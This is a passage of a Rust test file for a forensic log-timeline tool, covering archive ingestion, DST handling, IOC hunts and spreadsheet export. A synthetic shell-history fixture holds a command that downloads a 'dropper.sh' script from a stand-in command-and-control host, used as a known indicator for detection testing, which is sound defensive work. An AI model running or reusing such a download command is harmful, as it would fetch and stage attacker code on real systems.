    assert!(arch_raw.contains("\"archive_member\":\"[0]nested/audit.log\""), "raw={arch_raw}");
    assert!(arch_raw.contains("\"source_record_num\":\"1\""), "raw={arch_raw}");

    let xlsx_a = dir.join("date_only.xlsx");
    export_unified_timeline_session_xlsx_to_path(&sess_a_db, xlsx_a.to_str().unwrap(), None, None, None, false).unwrap();

    let mut wb_a: Xlsx<_> = open_workbook(&xlsx_a).unwrap();
    let names_a = wb_a.sheet_names().to_vec();
    assert!(names_a.contains(&"MASTER TIMELINE".to_string()));
    assert!(names_a.contains(&"MANIFEST".to_string()));
    assert!(names_a.contains(&"SOURCE COVERAGE".to_string()));
    assert!(names_a.contains(&"UTC COVERAGE".to_string()));
    assert!(names_a.contains(&"HUNT PARAMETERS".to_string()));
    assert!(!names_a.contains(&"IOC SEARCH RESULTS".to_string()));

    let utc_cov = wb_a.worksheet_range("UTC COVERAGE").unwrap();
    assert_eq!(utc_cov.get_value((0, 8)), Some(&Data::String("Unresolved excluded".to_string())));

    let manifest_a = wb_a.worksheet_range("MANIFEST").unwrap();
    let excluded_row = manifest_a.rows().find(|r| r.first() == Some(&Data::String("Excluded Undated Events".to_string())));
    assert_eq!(excluded_row.and_then(|r| r.get(1)), Some(&Data::String("4".to_string())));

    let params_a = wb_a.worksheet_range("HUNT PARAMETERS").unwrap();
    let has_effective_false = params_a.rows().any(|r| {
        r.first() == Some(&Data::String("includeUndatedEffective [1]".to_string()))
            && r.get(1) == Some(&Data::String("false".to_string()))
    });
    assert!(has_effective_false, "HUNT PARAMETERS must record includeUndatedEffective=false");

    // Pipeline B: Case-wide IOC hunt with synthetic known indicators
    let spec_ioc = TimelineQuerySpec {
        targets,
        indicators: vec!["198.51.100.77".to_string(), "evil-c2.example".to_string()],
        from_epoch: None,
        to_epoch: None,
        quick_search: None,
        column_filters: vec![],
        include_undated: true,
        sort_column: None,
        sort_desc: false,
        time_rule: HuntTimeRule {
            timezone: Some("Asia/Tokyo".to_string()),
            date_convention: None,
            year: Some(2026),
        },
        source_time_rules: HashMap::new(),
        match_any_timestamp_field: true,
        include_access_time: true,
        hide_benign_noise: false,
        fse_high_risk_only: false,
    };

    let sess_b_db = dir.join("sess_ioc.db");
    let build_b = prepare_timeline_session_headless(&spec_ioc, "sess_b", &sess_b_db).unwrap();
    // 198.51.100.77 hits modsec (dated), syslog (undated), bundle.tar.gz (dated); evil-c2.example hits modsec (undated) => 4 rows
    assert_eq!(build_b.total_matches, 4);
    assert_eq!(build_b.undated_matches, 2);
    assert_eq!(build_b.indicator_results.len(), 2);

    let xlsx_b = dir.join("ioc_hunt.xlsx");
    export_unified_timeline_session_xlsx_to_path(&sess_b_db, xlsx_b.to_str().unwrap(), None, None, None, false).unwrap();
    let mut wb_b: Xlsx<_> = open_workbook(&xlsx_b).unwrap();
    let names_b = wb_b.sheet_names().to_vec();
    assert!(names_b.contains(&"IOC SEARCH RESULTS".to_string()));
    assert!(names_b.contains(&"HUNT PARAMETERS".to_string()));
    assert!(names_b.contains(&"UTC COVERAGE".to_string()));
    let ioc_sheet = wb_b.worksheet_range("IOC SEARCH RESULTS").unwrap();
    assert_eq!(ioc_sheet.height(), 3); // header + 2 indicators
}

#[test]
fn linux_triage_folder_vs_individual_and_nested_archives() {
    use bzip2::write::BzEncoder;
    use log_parser_lib::commands::inventory_evidence;
    use lzma_rust2::{XzOptions, XzWriter};

    let dir = temp_dir("linux_triage_complete");
    let logs_dir = dir.join("var").join("log");
    let hidden_dir = dir.join(".binalyze").join(".hidden");
    std::fs::create_dir_all(&logs_dir).unwrap();
    std::fs::create_dir_all(&hidden_dir).unwrap();

    let gz_bytes = |text: &[u8]| -> Vec<u8> {
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(text).unwrap();
        enc.finish().unwrap()
    };
    let xz_bytes = |text: &[u8]| -> Vec<u8> {
        let mut out = Vec::new();
        let mut w = XzWriter::new(&mut out, XzOptions::with_preset(1)).unwrap();
        w.write_all(text).unwrap();
        w.finish().unwrap();
        out
    };
    let bz2_bytes = |text: &[u8]| -> Vec<u8> {
        let mut enc = BzEncoder::new(Vec::new(), bzip2::Compression::fast());
        enc.write_all(text).unwrap();
        enc.finish().unwrap()
    };

    // 1. Multiple GZIP access logs in the same directory
    std::fs::write(
        logs_dir.join("access.log.gz"),
        gz_bytes(b"198.51.100.10 - - [04/Dec/2026:10:00:00 +0000] \"GET /a0 HTTP/1.1\" 200 1\n"),
    )
    .unwrap();
    std::fs::write(
        logs_dir.join("access.log.1.gz"),
        gz_bytes(b"198.51.100.11 - - [04/Dec/2026:10:01:00 +0000] \"GET /a1 HTTP/1.1\" 200 1\n"),
    )
    .unwrap();
    std::fs::write(
        logs_dir.join("access.log.2.gz"),
        gz_bytes(b"198.51.100.12 - - [04/Dec/2026:10:02:00 +0000] \"GET /a2 HTTP/1.1\" 200 1\n"),
    )
    .unwrap();

    // 2. Multi-member GZIP
    let mut mm = gz_bytes(b"2026-12-04T10:03:00Z host1 sshd: member1\n");
    mm.extend(gz_bytes(b"2026-12-04T10:04:00Z host1 sshd: member2\n"));
    std::fs::write(logs_dir.join("multi.log.gz"), mm).unwrap();

    // 3. Extensionless signature-detected GZIP, XZ, and BZIP2 + extensioned .xz and .bz2
    std::fs::write(logs_dir.join("sig_gz"), gz_bytes(b"2026-12-04T10:05:00Z host1 sig_gz_hit\n")).unwrap();
    std::fs::write(logs_dir.join("sig_xz"), xz_bytes(b"2026-12-04T10:06:00Z host1 sig_xz_hit\n")).unwrap();
    std::fs::write(logs_dir.join("sig_bz2"), bz2_bytes(b"2026-12-04T10:07:00Z host1 sig_bz2_hit\n")).unwrap();
    std::fs::write(logs_dir.join("audit.log.xz"), xz_bytes(b"2026-12-04T10:08:00Z host1 ext_xz_hit\n")).unwrap();
    std::fs::write(logs_dir.join("audit.log.bz2"), bz2_bytes(b"2026-12-04T10:09:00Z host1 ext_bz2_hit\n")).unwrap();

    // 4. Hidden directory + extensionless log
    std::fs::write(hidden_dir.join("syslog"), "2026-12-04T10:10:00Z host1 hidden_syslog_hit\n").unwrap();

    // 5. Plain TAR archive
    let tar_path = dir.join("plain.tar");
    {
        let mut tb = tar::Builder::new(std::fs::File::create(&tar_path).unwrap());
        let p = b"2026-12-04T10:11:00Z host1 plain_tar_hit\n";
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(p.len() as u64);
        hdr.set_mode(0o644);
        hdr.set_cksum();
        tb.append_data(&mut hdr, "etc/plain.log", &p[..]).unwrap();
        tb.finish().unwrap();
    }

    // 6. TAR.GZ archive
    let tgz_path = dir.join("bundle.tar.gz");
    let tgz_bytes = {
        let mut raw_tar = Vec::new();
        {
            let mut tb = tar::Builder::new(&mut raw_tar);
            let p1 = b"2026-12-04T10:12:00Z host1 targz_hit\n";
            let mut h1 = tar::Header::new_gnu();
            h1.set_size(p1.len() as u64);
            h1.set_mode(0o644);
            h1.set_cksum();
            tb.append_data(&mut h1, "var/log/targz.log", &p1[..]).unwrap();
            let deep_xz = xz_bytes(b"2026-12-04T10:13:00Z host1 nested_xz_hit\n");
            let mut h2 = tar::Header::new_gnu();
            h2.set_size(deep_xz.len() as u64);
            h2.set_mode(0o644);
            h2.set_cksum();
            tb.append_data(&mut h2, "var/log/deep.log.xz", &deep_xz[..]).unwrap();
            tb.finish().unwrap();
        }
        gz_bytes(&raw_tar)
    };
    std::fs::write(&tgz_path, &tgz_bytes).unwrap();

    // 7. Nested compressed archive: outer.zip -> inner.tar.gz -> (var/log/targz.log, var/log/deep.log.xz)
    let nested_zip_path = dir.join("outer.zip");
    {
        let mut zw = zip::ZipWriter::new(std::fs::File::create(&nested_zip_path).unwrap());
        let opts = zip::write::SimpleFileOptions::default();
        zw.start_file("inner.tar.gz", opts).unwrap();
        zw.write_all(&tgz_bytes).unwrap();
        zw.finish().unwrap();
    }

    // Verify folder inventory vs individual-file ingestion
    let inv = inventory_evidence(&dir, usize::MAX);
    assert_eq!(inv.regular_files_seen, 13);
    assert_eq!(inv.files.len(), 13);
    assert!(inv.unsupported_files.is_empty());
    assert!(inv.scan_errors.is_empty());

    let folder_db_dir = temp_dir("linux_triage_folder_dbs");
    let indiv_db_dir = temp_dir("linux_triage_indiv_dbs");
    let mut total_rows = 0i64;
    let mut nested_member_seen = false;

    for (idx, item) in inv.files.iter().enumerate() {
        let p = Path::new(&item.path);
        let sheet = tabular_import::list_sheet_names(p).unwrap().into_iter().next().unwrap();
        let f_db = folder_db_dir.join(format!("f_{idx}.sqlite3"));
        let i_db = indiv_db_dir.join(format!("i_{idx}.sqlite3"));
        let f_res = tabular_import::import_into_db(p, &sheet, &f_db, |_, _| {}).unwrap();
        let i_res = tabular_import::import_into_db(p, &sheet, &i_db, |_, _| {}).unwrap();
        assert_eq!(f_res.row_count, i_res.row_count, "folder vs individual row_count mismatch for {}", item.path);
        assert!(f_res.row_count > 0, "expected rows for {}", item.path);
        total_rows += f_res.row_count;

        if item.name == "outer.zip" {
            let conn = db::open(&f_db).unwrap();
            let hit_count = fts_hits(&conn, "nested_xz_hit");
            assert_eq!(hit_count, 1, "nested .zip -> .tar.gz -> .log.xz must be searchable");
            let member: String = conn
                .query_row(
                    "SELECT archive_member FROM rows WHERE raw_evidence LIKE '%nested_xz_hit%' LIMIT 1",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(member, "[0]inner.tar.gz![1]var/log/deep.log.xz");
            nested_member_seen = true;
        }
    }
    assert!(nested_member_seen);
    // 3 access gz + 2 multi gz + 5 sig/ext (gz/xz/bz2) + 1 hidden syslog + 1 plain tar + 2 tgz + 2 outer.zip = 16 rows
    assert_eq!(total_rows, 16);
}

#[test]
fn section4_and_5_dst_precision_precedence_accesstime_and_hunt_modes() {
    use calamine::{open_workbook, Data, Reader, Xlsx};
    use log_parser_lib::commands::FileTarget;
    use log_parser_lib::intel::roles::{set_column_role_status, RoleDecisionStatus};
    use log_parser_lib::intel::time::{normalize_confirmed_timestamp_column, HuntTimeRule};
    use log_parser_lib::timeline_session::{
        export_unified_timeline_session_xlsx_to_path, prepare_timeline_session_headless,
        query_session_page, TimelineQuerySpec,
    };
    use std::collections::HashMap;

    let dir = temp_dir("sec4_5_validation");

    // 1. Extended Zsh history + Apache error log + SUSE zypp
    let zsh_path = dir.join(".zsh_history");
    std::fs::write(&zsh_path, ": 1795996800:0;curl https://evil-c2.example/dropper.sh\n").unwrap();

    let apache_err = dir.join("apache_error.log");
    std::fs::write(
        &apache_err,
        "[Sun Nov 01 01:30:00.123456 2026] [core:error] [pid 10] ambiguous dst event 198.51.100.77\n\
         [Sun Mar 08 02:30:00 2026] [core:error] [pid 11] nonexistent spring-forward 198.51.100.77\n\
         [Fri Nov 20 14:00:00 2026] [core:notice] [pid 12] normal apache notice\n",
    )
    .unwrap();

    let zypp_path = dir.join("zypp_history");
    std::fs::write(
        &zypp_path,
        "2026-11-20 10:00:00|install|curl|8.0.1-1|x86_64|root@host\n",
    )
    .unwrap();

    // 2. Microsecond sub-ms ordering log
    let zabbix_path = dir.join("zabbix_subms.log");
    std::fs::write(
        &zabbix_path,
        "2026/11/20 12:00:00.001900 second-in-same-ms\n\
         2026/11/20 12:00:00.001100 first-in-same-ms\n",
    )
    .unwrap();

    // 3. SQLite artifact + WAL sidecar (keep WAL uncheckpointed on disk while importing read-only)
    let sqlite_path = dir.join("state.sqlite");
    let _wal_holder = {
        let c = rusqlite::Connection::open(&sqlite_path).unwrap();
        c.execute_batch(
            "PRAGMA journal_mode=WAL;
             PRAGMA wal_autocheckpoint=0;
             CREATE TABLE entries (id INTEGER PRIMARY KEY, note TEXT);
             INSERT INTO entries (note) VALUES ('committed_row');",
        )
        .unwrap();
        c.execute("INSERT INTO entries (note) VALUES ('wal_only 198.51.100.77')", []).unwrap();
        c
    };
    assert!(dir.join("state.sqlite-wal").exists(), "WAL sidecar must exist on disk");
    let sqlite_mtime_before = std::fs::metadata(&sqlite_path).unwrap().modified().unwrap();

    // 4. Data Mapping test: AccessTime as primary mapped column
    let fse_atime_only = dir.join("atime_only.csv");
    std::fs::write(
        &fse_atime_only,
        "FullPath,AccessTime\n\
         /etc/cron.d/persist,2026-11-22 17:18:48\n",
    )
    .unwrap();

    let fse_db_path = dir.join("atime_only.sqlite3");
    tabular_import::import_into_db(&fse_atime_only, "", &fse_db_path, |_, _| {}).unwrap();
    {
        let mut fconn = db::open(&fse_db_path).unwrap();
        let fcols = db::load_columns(&fconn).unwrap();
        set_column_role_status(&fconn, &fcols, "timestamp", "accesstime", RoleDecisionStatus::Confirmed).unwrap();
        normalize_confirmed_timestamp_column(&mut fconn, &fcols, Some("UTC")).unwrap();
    }

    // 5. Benign noise + IOC test (explicit IOC must NEVER be suppressed by hide_benign_noise)
    let cron_noise = dir.join("cron_syslog.log");
    std::fs::write(
        &cron_noise,
        "2026-11-20T15:00:00Z host1 CRON[100]: (root) CMD (/tmp/evil-c2.example 198.51.100.77)\n",
    )
    .unwrap();

    let mut targets = Vec::new();
    for p in [&zsh_path, &apache_err, &zypp_path, &zabbix_path, &sqlite_path, &cron_noise] {
        let sheet = tabular_import::list_sheet_names(p).unwrap().into_iter().next().unwrap();
        let cache_db = dir.join(format!("{}.sqlite3", p.file_name().unwrap().to_string_lossy()));
        tabular_import::import_into_db(p, &sheet, &cache_db, |_, _| {}).unwrap();
        targets.push(FileTarget {
            path: p.to_string_lossy().to_string(),
            sheet: Some(sheet),
            cache_db_path: Some(cache_db.to_string_lossy().to_string()),
        });
    }
    targets.push(FileTarget {
        path: fse_atime_only.to_string_lossy().to_string(),
        sheet: Some("atime_only".into()),
        cache_db_path: Some(fse_db_path.to_string_lossy().to_string()),
    });

    assert_eq!(std::fs::metadata(&sqlite_path).unwrap().modified().unwrap(), sqlite_mtime_before);

    let sq_conn = db::open(&dir.join("state.sqlite.sqlite3")).unwrap();
    assert_eq!(fts_hits(&sq_conn, "\"wal_only\""), 1);
    let zsh_conn = db::open(&dir.join(".zsh_history.sqlite3")).unwrap();
    let zsh_ts: String = zsh_conn.query_row("SELECT norm_time FROM rows LIMIT 1", [], |r| r.get(0)).unwrap();
    assert_eq!(zsh_ts, "2026-11-30T00:00:00Z");

    // Mode A: Bounded date-only hunt with include_access_time=false, source override America/New_York on apache_error.log
    let mut source_rules = HashMap::new();
    source_rules.insert(
        apache_err.to_string_lossy().to_string(),
        HuntTimeRule { timezone: Some("America/New_York".into()), date_convention: None, year: Some(2026) },
    );
    let spec_mode_a = TimelineQuerySpec {
        targets: targets.clone(),
        indicators: vec![],
        from_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-01T00:00:00Z").unwrap().timestamp_millis()),
        to_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-30T23:59:59Z").unwrap().timestamp_millis()),
        quick_search: None,
        column_filters: vec![],
        include_undated: true,
        sort_column: None,
        sort_desc: false,
        time_rule: HuntTimeRule { timezone: Some("Europe/Berlin".into()), date_convention: None, year: Some(2026) },
        source_time_rules: source_rules.clone(),
        match_any_timestamp_field: true,
        include_access_time: false,
        hide_benign_noise: true,
        fse_high_risk_only: false,
    };

    let sess_a = dir.join("mode_a.db");
    let res_a = prepare_timeline_session_headless(&spec_mode_a, "mode_a", &sess_a).unwrap();
    assert_eq!(res_a.per_source_counts.get(&fse_atime_only.to_string_lossy().to_string()).copied(), Some(0));
    let (pages, _, _) = query_session_page(&sess_a, 1, 50, Some("in-same-ms"), None, None, false).unwrap();
    assert_eq!(pages.len(), 2);
    assert!(pages[0].details.as_deref().unwrap_or("").contains("first-in-same-ms"));
    assert!(pages[1].details.as_deref().unwrap_or("").contains("second-in-same-ms"));

    let xlsx_a = dir.join("mode_a.xlsx");
    let exp_a = export_unified_timeline_session_xlsx_to_path(&sess_a, xlsx_a.to_str().unwrap(), None, None, None, false).unwrap();
    assert_eq!(exp_a.total_exported, res_a.total_matches);
    let mut wb_a: Xlsx<_> = open_workbook(&xlsx_a).unwrap();
    let names_a = wb_a.sheet_names().to_vec();
    assert!(names_a.contains(&"UNRESOLVED TIMESTAMPS".to_string()));
    assert!(!names_a.contains(&"UNDATED IOC HITS".to_string()));
    let unres = wb_a.worksheet_range("UNRESOLVED TIMESTAMPS").unwrap();
    let dst_row = unres.rows().find(|r| r.get(5) == Some(&Data::String("ambiguous_dst".into()))).expect("ambiguous_dst row");
    assert_eq!(dst_row.get(7), Some(&Data::String("2026-11-01T05:30:00.123456Z".into())));
    assert_eq!(dst_row.get(8), Some(&Data::String("2026-11-01T06:30:00.123456Z".into())));
    assert_eq!(dst_row.get(9), Some(&Data::String("false (excluded diagnostic)".into())));

    // Mode C: IOC search WITH date bounds + overlapping indicators + hide_benign_noise=true + include_access_time=true
    let spec_mode_c = TimelineQuerySpec {
        targets,
        indicators: vec!["198.51.100.77".into(), "198.51.100.77".into(), "evil-c2.example".into()],
        from_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-20T00:00:00Z").unwrap().timestamp_millis()),
        to_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-30T23:59:59Z").unwrap().timestamp_millis()),
        quick_search: None,
        column_filters: vec![],
        include_undated: true,
        sort_column: None,
        sort_desc: false,
        time_rule: HuntTimeRule { timezone: Some("Europe/Berlin".into()), date_convention: None, year: Some(2026) },
        source_time_rules: source_rules,
        match_any_timestamp_field: true,
        include_access_time: true,
        hide_benign_noise: true,
        fse_high_risk_only: false,
    };
    let sess_c = dir.join("mode_c.db");
    let res_c = prepare_timeline_session_headless(&spec_mode_c, "mode_c", &sess_c).unwrap();
    assert_eq!(res_c.total_matches, 5, "per_source_counts={:?}", res_c.per_source_counts);
    assert_eq!(res_c.undated_matches, 3);
    assert_eq!(res_c.per_source_counts.get(&cron_noise.to_string_lossy().to_string()).copied(), Some(1));

    let xlsx_c = dir.join("mode_c.xlsx");
    let exp_c = export_unified_timeline_session_xlsx_to_path(&sess_c, xlsx_c.to_str().unwrap(), None, None, None, false).unwrap();
    assert_eq!(exp_c.total_exported, 5);
    let mut wb_c: Xlsx<_> = open_workbook(&xlsx_c).unwrap();
    let names_c = wb_c.sheet_names().to_vec();
    assert!(names_c.contains(&"MASTER TIMELINE".to_string()));
    assert!(names_c.contains(&"UNDATED IOC HITS".to_string()));
    assert!(names_c.contains(&"IOC SEARCH RESULTS".to_string()));
    let master_c = wb_c.worksheet_range("MASTER TIMELINE").unwrap();
    let undated_c = wb_c.worksheet_range("UNDATED IOC HITS").unwrap();
    assert_eq!(master_c.height(), 3);
    assert_eq!(undated_c.height(), 4);
    let manifest_c = wb_c.worksheet_range("MANIFEST").unwrap();
    let total_row = manifest_c.rows().find(|r| r.first() == Some(&Data::String("Total Exported Events".into()))).unwrap();
    assert_eq!(total_row.get(1), Some(&Data::String("5".into())));
}

#[test]
fn section6_and_7_3rdhunt_synthetic_oversized_and_large_export_completeness() {
    use calamine::{open_workbook, Data, Reader, Xlsx};
    use log_parser_lib::commands::FileTarget;
    use log_parser_lib::intel::time::HuntTimeRule;
    use log_parser_lib::timeline_session::{
        export_unified_timeline_session_csv_to_path, export_unified_timeline_session_xlsx_to_path,
        prepare_timeline_session_headless, TimelineQuerySpec,
    };
    use std::collections::HashMap;

    let dir = temp_dir("sec6_7_synthetic");

    let modsec_path = dir.join("modsec_synthetic.log");
    let mut modsec_text = String::new();
    for i in 0..10 {
        modsec_text.push_str(&format!("[22/Nov/2026:19:41:25 -0500] 1795394485 198.51.100.{i} 5500{i} 192.0.2.10 443\n"));
    }
    let big_pad = "A".repeat(36_000);
    modsec_text.push_str(&format!("[22/Nov/2026:19:41:26 -0500] 1795394486 {big_pad}\n"));
    std::fs::write(&modsec_path, modsec_text).unwrap();

    let ny_dst_path = dir.join("ny_dst_34.log");
    let mut dst_text = String::new();
    for i in 0..34 {
        dst_text.push_str(&format!("2026-11-01 01:30:00 app1 sshd[{i}]: DST rollback record {i}\n"));
    }
    std::fs::write(&ny_dst_path, dst_text).unwrap();

    let bin_path = dir.join("artifact.bin");
    std::fs::write(&bin_path, b"\x00\x01\x02extracted_binary_marker_string\x00\x03").unwrap();

    let mut targets = Vec::new();
    for p in [&modsec_path, &ny_dst_path, &bin_path] {
        let sheet = tabular_import::list_sheet_names(p).unwrap().into_iter().next().unwrap();
        let cache_db = dir.join(format!("{}.sqlite3", p.file_name().unwrap().to_string_lossy()));
        tabular_import::import_into_db(p, &sheet, &cache_db, |_, _| {}).unwrap();
        targets.push(FileTarget {
            path: p.to_string_lossy().to_string(),
            sheet: Some(sheet),
            cache_db_path: Some(cache_db.to_string_lossy().to_string()),
        });
    }

    let mut source_rules = HashMap::new();
    source_rules.insert(
        ny_dst_path.to_string_lossy().to_string(),
        HuntTimeRule { timezone: Some("America/New_York".into()), date_convention: None, year: Some(2026) },
    );

    let spec = TimelineQuerySpec {
        targets,
        indicators: vec![],
        from_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-01T00:00:00Z").unwrap().timestamp_millis()),
        to_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-24T23:59:59Z").unwrap().timestamp_millis()),
        quick_search: None,
        column_filters: vec![],
        include_undated: true,
        sort_column: None,
        sort_desc: false,
        time_rule: HuntTimeRule { timezone: Some("Asia/Tokyo".into()), date_convention: None, year: Some(2026) },
        source_time_rules: source_rules,
        match_any_timestamp_field: true,
        include_access_time: false,
        hide_benign_noise: false,
        fse_high_risk_only: false,
    };

    let sess_db = dir.join("sec6.db");
    let build = prepare_timeline_session_headless(&spec, "sec6", &sess_db).unwrap();
    assert_eq!(build.total_matches, 11);
    assert_eq!(build.coverage_status, "partial", "binary-string source must keep coverage partial");

    let sconn = rusqlite::Connection::open(&sess_db).unwrap();
    let utc_check: String = sconn
        .query_row("SELECT utc_text FROM timeline_events WHERE source_row_num=1 AND file_name='modsec_synthetic.log'", [], |r| r.get(0))
        .unwrap();
    assert_eq!(utc_check, "2026-11-23T00:41:25Z");

    let xlsx_path = dir.join("sec6_export.xlsx");
    let exp = export_unified_timeline_session_xlsx_to_path(&sess_db, xlsx_path.to_str().unwrap(), None, None, None, false).unwrap();
    assert_eq!(exp.total_exported, 11);

    let companion_csv = dir.join("sec6_export_complete.csv");
    assert!(companion_csv.exists(), "companion CSV must be generated when Excel cell limit is exceeded");
    let csv_body = std::fs::read_to_string(&companion_csv).unwrap();
    assert!(csv_body.contains(&big_pad), "companion CSV must contain full untruncated >32k field");

    let mut wb: Xlsx<_> = open_workbook(&xlsx_path).unwrap();
    let unres = wb.worksheet_range("UNRESOLVED TIMESTAMPS").unwrap();
    let dst_count = unres.rows().filter(|r| r.get(5) == Some(&Data::String("ambiguous_dst".into()))).count();
    assert_eq!(dst_count, 34, "all 34 DST rollback rows must be preserved with ambiguity");

    let manifest = wb.worksheet_range("MANIFEST").unwrap();
    let cov_row = manifest.rows().find(|r| r.first() == Some(&Data::String("Forensic Coverage Status".into()))).unwrap();
    assert_eq!(cov_row.get(1), Some(&Data::String("partial".into())));
    let ver_row = manifest.rows().find(|r| r.first() == Some(&Data::String("Application Version".into()))).unwrap();
    assert_eq!(ver_row.get(1), Some(&Data::String(env!("CARGO_PKG_VERSION").into())));
    let commit_row = manifest.rows().find(|r| r.first() == Some(&Data::String("Build Commit".into()))).unwrap();
    assert_ne!(commit_row.get(1), Some(&Data::String(String::new())));

    let large_db = dir.join("large_105k.db");
    {
        let lconn = rusqlite::Connection::open(&large_db).unwrap();
        lconn.execute_batch(
            "PRAGMA journal_mode=WAL;
             CREATE TABLE session_metadata (key TEXT PRIMARY KEY, value TEXT NOT NULL);
             CREATE TABLE timeline_events (
                 stable_event_id TEXT PRIMARY KEY, source_path TEXT NOT NULL, file_name TEXT NOT NULL,
                 sheet_name TEXT, source_row_num INTEGER NOT NULL, epoch_ms INTEGER,
                 subsec_nanos INTEGER NOT NULL DEFAULT 0, time_status INTEGER NOT NULL,
                 utc_text TEXT, user TEXT, host TEXT, action TEXT, details TEXT,
                 mitre_tags TEXT, raw_fields_json TEXT
             );
             INSERT INTO session_metadata VALUES ('coverage_status', 'complete');
             INSERT INTO session_metadata VALUES ('source_errors', '[]');
             INSERT INTO session_metadata VALUES ('source_counts', '{\"large.log\":105000}');
             INSERT INTO session_metadata VALUES ('source_time_coverage', '[]');",
        ).unwrap();
        let tx = lconn.unchecked_transaction().unwrap();
        {
            let mut st = tx.prepare(
                "INSERT INTO timeline_events VALUES (?1, 'large.log', 'large.log', 'large', ?2, ?3, 0, 0, '2026-11-23T00:00:00Z', 'u', 'h', 'act', 'det', '', '{}')",
            ).unwrap();
            for i in 1..=105_000i64 {
                st.execute(rusqlite::params![format!("id_{i}"), i, 1795392000000i64 + i]).unwrap();
            }
        }
        tx.commit().unwrap();
    }
    let large_xlsx = dir.join("large_105k.xlsx");
    let large_csv = dir.join("large_105k.csv");
    let res_lx = export_unified_timeline_session_xlsx_to_path(&large_db, large_xlsx.to_str().unwrap(), None, None, None, false).unwrap();
    let res_lc = export_unified_timeline_session_csv_to_path(&large_db, large_csv.to_str().unwrap(), None, None, None, false).unwrap();
    assert_eq!(res_lx.total_exported, 105_000);
    assert_eq!(res_lc.total_exported, 105_000);
}
